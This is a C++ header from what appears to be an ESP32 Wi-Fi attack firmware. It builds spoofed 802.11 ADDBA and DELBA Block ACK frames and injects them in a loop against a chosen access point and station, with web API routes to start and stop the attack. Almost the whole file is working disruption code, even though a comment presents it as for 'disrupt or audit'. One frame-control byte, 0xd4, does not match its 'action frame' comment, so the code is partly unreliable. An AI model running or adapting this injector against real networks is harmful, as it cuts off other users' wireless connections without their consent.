#pragma once
// addba_inject.h — ADDBA / DELBA frame injection.
// Injects ADDBA (Add Block ACK) and DELBA (Delete Block ACK) action frames to
// disrupt or audit 802.11e Block ACK session negotiation.
// Prefix: aba_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

#define ABA_MAX_TID 7

static bool aba_running = false;
static TaskHandle_t aba_task = nullptr;
static volatile uint32_t aba_errors = 0;
static uint8_t aba_bssid[6];
static uint8_t aba_sta[6];
static uint8_t aba_ch = 0;
static uint32_t aba_sent = 0;
static bool aba_send_addba = true;
static bool aba_send_delba = true;
static uint8_t aba_tid_mask = 0xff;  // bitmask of TIDs to target (bit 0 = TID0…bit 7 = TID7)

static String aba_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// ADDBA Request: category=3 (Block ACK), action=0 (ADDBA Request)
static size_t aba_build_addba_req(uint8_t *buf, const uint8_t *dst, const uint8_t *src, uint8_t tid,
                                  uint8_t dialog_token) {
  uint8_t *p = buf;
  *p++ = 0xd4;
  *p++ = 0x00;  // action frame
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, dst, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;

  *p++ = 0x03;  // category: Block ACK
  *p++ = 0x00;  // action: ADDBA Request
  *p++ = dialog_token;

  // Block ACK Parameter Set: buf_size=64, tid, A-MSDU=no, policy=immediate
  uint16_t ba_param = (uint16_t)((64 << 6) | (tid << 2) | 0x02);
  *p++ = (uint8_t)(ba_param & 0xff);
  *p++ = (uint8_t)(ba_param >> 8);

  // Block ACK timeout: 0 (no timeout)
  *p++ = 0x00;
  *p++ = 0x00;

  // Starting Sequence Control
  *p++ = 0x00;
  *p++ = 0x00;

  return (size_t)(p - buf);
}

// DELBA: category=3, action=2 (DELBA)
static size_t aba_build_delba(uint8_t *buf, const uint8_t *dst, const uint8_t *src, uint8_t tid,
                              bool initiator) {
  uint8_t *p = buf;
  *p++ = 0xd4;
  *p++ = 0x00;
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, dst, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;

  *p++ = 0x03;  // category: Block ACK
  *p++ = 0x02;  // action: DELBA

  // DELBA Parameter Set: initiator bit + TID
  uint16_t del_param = (uint16_t)(((uint16_t)(initiator ? 1 : 0) << 11) | (tid << 12));
  *p++ = (uint8_t)(del_param & 0xff);
  *p++ = (uint8_t)(del_param >> 8);

  // Reason code: 39 (TIMEOUT)
  *p++ = 0x27;
  *p++ = 0x00;

  return (size_t)(p - buf);
}

static void aba_run(void *) {
  uint8_t frame[64];
  uint8_t token = 1;
  aba_errors = 0;

  while (aba_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    for (int tid = 0; tid <= ABA_MAX_TID; tid++) {
      if (!(aba_tid_mask & (1 << tid)))
        continue;

      if (aba_send_addba) {
        // AP→STA ADDBA request
        size_t n = aba_build_addba_req(frame, aba_sta, aba_bssid, tid, token++);
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
        if (err == ESP_OK)
          aba_sent++;
        else if (++aba_errors == 1)
          Serial.printf("[addba_inject] ADDBA TX: %s\n", esp_err_to_name(err));
      }

      if (aba_send_delba) {
        // DELBA from AP direction
        size_t n = aba_build_delba(frame, aba_sta, aba_bssid, tid, true);
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
        if (err == ESP_OK)
          aba_sent++;

        // DELBA from STA direction (reverse)
        n = aba_build_delba(frame, aba_bssid, aba_sta, tid, false);
        esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
        aba_sent++;
      }
    }

    vTaskDelay(pdMS_TO_TICKS(10));
  }
  aba_task = nullptr;
  vTaskDelete(nullptr);
}

static bool aba_start(const String &q) {
  String bs = aba_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    aba_bssid[i] = (uint8_t)_b[i];

  String sta = aba_get(q, "sta");
  if (sta.length() == 17) {
    unsigned _s[6] = {0};
    sscanf(sta.c_str(), "%x:%x:%x:%x:%x:%x", &_s[0], &_s[1], &_s[2], &_s[3], &_s[4], &_s[5]);
    for (int i = 0; i < 6; i++)
      aba_sta[i] = (uint8_t)_s[i];
  } else {
    memset(aba_sta, 0xff, 6);
  }

  String ch = aba_get(q, "ch");
  if (ch.length())
    aba_ch = ch.toInt();
  String mode = aba_get(q, "mode");
  aba_send_addba = (mode != "delba");
  aba_send_delba = (mode != "addba");

  String tid = aba_get(q, "tid");
  if (tid.length())
    aba_tid_mask = (uint8_t)tid.toInt();
  if (!aba_tid_mask)
    aba_tid_mask = 0xff;

  if (aba_ch)
    esp_wifi_set_channel(aba_ch, WIFI_SECOND_CHAN_NONE);
  aba_sent = 0;
  aba_errors = 0;
  aba_running = true;
  xTaskCreate(aba_run, "addba_inject", 4096, nullptr, 5, &aba_task);
  return true;
}

static void aba_stop() {
  aba_running = false;
}

static void aba_routes() {
  extern WebServer server;
  server.on("/api/addba/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("addba_inject", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/addba/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("addba_inject");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/addba/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(aba_running ? 1 : 0) + ",\"sent\":" + String(aba_sent) +
                    ",\"errors\":" + String(aba_errors) + ",\"tid_mask\":" + String(aba_tid_mask) +
                    "}");
  });
}
